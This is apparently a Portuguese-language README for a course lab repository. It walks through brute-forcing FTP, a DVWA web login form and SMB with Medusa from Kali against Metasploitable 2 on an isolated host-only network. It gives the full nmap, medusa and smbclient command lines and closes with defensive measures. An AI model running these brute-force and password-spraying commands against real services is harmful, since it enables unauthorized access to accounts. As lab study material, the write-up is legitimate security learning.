# dio-lab-medusa-bruteforce

Repositório criado para documentar meu aprendizado no desafio de Cibersegurança da Santander (DIO), focando na simulação prática de ataques de força bruta e password spraying com Kali Linux e Medusa em ambiente controlado.

> Aviso: Todo o conteúdo aqui é apenas para estudo e testes em laboratório isolado. Nunca use essas técnicas contra sistemas ou redes sem autorização.

---

## Como montei o laboratório
Para não expor nada fora da rede local, o ambiente usa duas máquinas virtuais em modo **Host-Only** no VirtualBox:

* **Atacante:** Kali Linux (`192.168.56.101`)
* **Alvo:** Metasploitable 2 (`192.168.56.102`), rodando também o **DVWA**

Primeiro fiz o reconhecimento básico com o Nmap para mapear as portas abertas que interessam para o teste:

    nmap -sV -p 21,80,139,445 192.168.56.102

Com isso, os alvos ficaram claros:
* **21 (FTP)** — `vsftpd`
* **80 (HTTP)** — DVWA
* **445 (SMB)** — Samba

---

## Wordlists
Subi duas listas bem simples aqui no repositório para demonstrar os ataques sem demorar horas rodando:
* `users.txt` — usuários comuns/padrão
* `senhas.txt` — senhas fracas conhecidas

---

## Cenários testados

### 1. Força bruta em FTP (porta 21)
Como o FTP passa as credenciais em texto claro e o serviço padrão não bloqueia tentativas repetidas, o Medusa consegue testar a lista bem rápido:

    medusa -h 192.168.56.102 -U users.txt -P senhas.txt -M ftp -t 4

Validando o acesso depois de encontrar a credencial (`msfadmin` / `msfadmin`):

    ftp 192.168.56.102

### 2. Automação em formulário web (DVWA)
Com o DVWA no nível *Low*, dá para usar o módulo `web-form` do Medusa para testar senhas direto no login HTTP:

    medusa -h 192.168.56.102 -u admin -P senhas.txt -M web-form -m FORM:"/dvwa/login.php^username=^USER^&password=^PASS^&Login=Login^" -m DENY-SIGNAL:"Login failed"

### 3. Password spraying em SMB (porta 445)
Em vez de jogar mil senhas em cima de um único usuário (o que geralmente trava a conta rápido), o *password spraying* testa **uma senha comum** contra vários usuários de uma vez:

    medusa -h 192.168.56.102 -U users.txt -p msfadmin -M smbnt

Para validar o que o usuário consegue enxergar nos compartilhamentos:

    smbclient -L //192.168.56.102 -U msfadmin

---

## Como evitar isso na prática
Algumas medidas simples já resolvem a maior parte do problema:

* **Senhas fortes e nada de padrão:** trocar credenciais default de instalação e usar senhas longas.
* **Limite de tentativas:** colocar *rate limiting*, bloqueio temporário de conta e ferramentas como **Fail2ban** em serviços expostos.
* **MFA / 2FA:** sempre que possível, não depender só de usuário e senha.
* **Aposentar FTP puro:** usar **SFTP** ou **FTPS** para trafegar tudo criptografado.
* **Fechar o SMB:** desativar SMBv1 e não deixar a porta `445` aberta para a internet.
* **Proteger formulários web:** adicionar CAPTCHA após algumas falhas e atraso progressivo entre as tentativas.

---

## O que aprendi no desafio
Foi bom para reforçar na prática como serviços básicos sem bloqueio de tentativas caem fácil com o Medusa e o quanto a configuração defensiva (limitar acessos, criptografar o tráfego e monitorar logs) faz diferença no dia a dia.
